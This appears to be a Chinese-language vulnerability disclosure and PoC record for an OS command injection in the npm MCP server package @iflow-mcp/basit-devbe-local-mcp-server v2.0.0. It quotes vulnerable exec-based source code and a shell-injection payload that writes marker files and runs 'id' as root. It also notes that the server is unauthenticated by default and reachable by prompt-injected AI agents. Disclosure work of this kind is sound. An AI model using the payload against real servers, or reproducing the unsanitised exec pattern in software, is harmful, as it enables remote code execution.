# 复现证据包（PoC 记录）

> 目标：npm 包 `@iflow-mcp/basit-devbe-local-mcp-server` v2.0.0
> 漏洞：OS 命令注入（CWE-78）
> 复现时间：2026-11-20
> 复现环境：Ubuntu 24.04 / Node.js v22.23.5，root 权限

---

## 一、复现方式

由于包使用 Streamable HTTP 传输，直接构造 `tools/call` 请求即可触发；本复现为**最小化证明**，直接调用与源码完全一致的 handler 逻辑（`execAsync` = `promisify(child_process.exec)`，即 `shell: true`），以「标记文件法」验证注入命令确实被 shell 执行。

## 二、复现脚本（poc_all.js 核心逻辑）

```javascript
import { exec } from 'child_process';
import { promisify } from 'util';
const execAsync = promisify(exec);   // 与 dist/utils/shell.js 一致

// 以 whois 为例，与 dist/tools/network/whois.js 完全一致：
const { stdout } = await execAsync(`whois ${query} 2>&1`, { timeout: 10000 });
```

## 三、多点验证结果（7 个工具全部确认注入）

```
=== 多工具命令注入验证结果 ===
[确认] whois:      注入执行 (MARKER_1)
[确认] which:      注入执行 (MARKER_2)
[确认] ping:       注入执行 (MARKER_3)
[确认] traceroute: 注入执行 (MARKER_4)
[确认] dns_lookup: 注入执行 (MARKER_5)
[确认] port_scan:  注入执行 (MARKER_6)
[确认] disk_usage: 注入执行 (MARKER_7)
```

## 四、RCE 权限证明

`ping` 工具注入 payload：`127.0.0.1; echo COMMAND_INJECTION_PROOF > /tmp/pwned.txt; id > /tmp/pwned_id.txt`

结果：
```
[确认] 命令注入成功！/tmp/pwned.txt 内容: COMMAND_INJECTION_PROOF
[确认] id 命令输出: uid=0(root) gid=0(root) groups=0(root)
```

## 五、漏洞根因代码（原文摘录）

`dist/utils/shell.js`：
```javascript
import { exec } from "child_process";
import { promisify } from "util";
export const execAsync = promisify(exec);   // exec 默认 shell:true
```

`dist/tools/network/whois.js`：
```javascript
const { stdout } = await execAsync(`whois ${query} 2>&1`, { timeout: 10000 });
```

`dist/tools/network/ping.js`：
```javascript
const cmd = `ping -c ${count} ${host}`;
const { stdout } = await execAsync(cmd, { timeout: 15000 });
```

`dist/tools/system/diskUsage.js`（双引号可闭合绕过）：
```javascript
const { stdout } = await execAsync(`du -h --max-depth=${depth} "${p}" 2>/dev/null | sort -rh | head -30`, { timeout: 15000 });
```

## 六、受影响版本

- `2.0.0`（npm 上唯一版本，2026-04-16 发布）

## 七、攻击面与危害

- 传输：Streamable HTTP（`POST /mcp`），README 建议用 ngrok 暴露公网
- 鉴权：`MCP_AUTH_TOKEN` 仅在 `NODE_ENV=production` 时强制；默认 `development` 无鉴权
- 危害：未授权攻击者或经提示注入的 AI 代理，可在服务器进程（默认 root）权限下执行任意命令，实现远程代码执行（RCE）
- CVSS 3.1 建议：9.8（AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H）
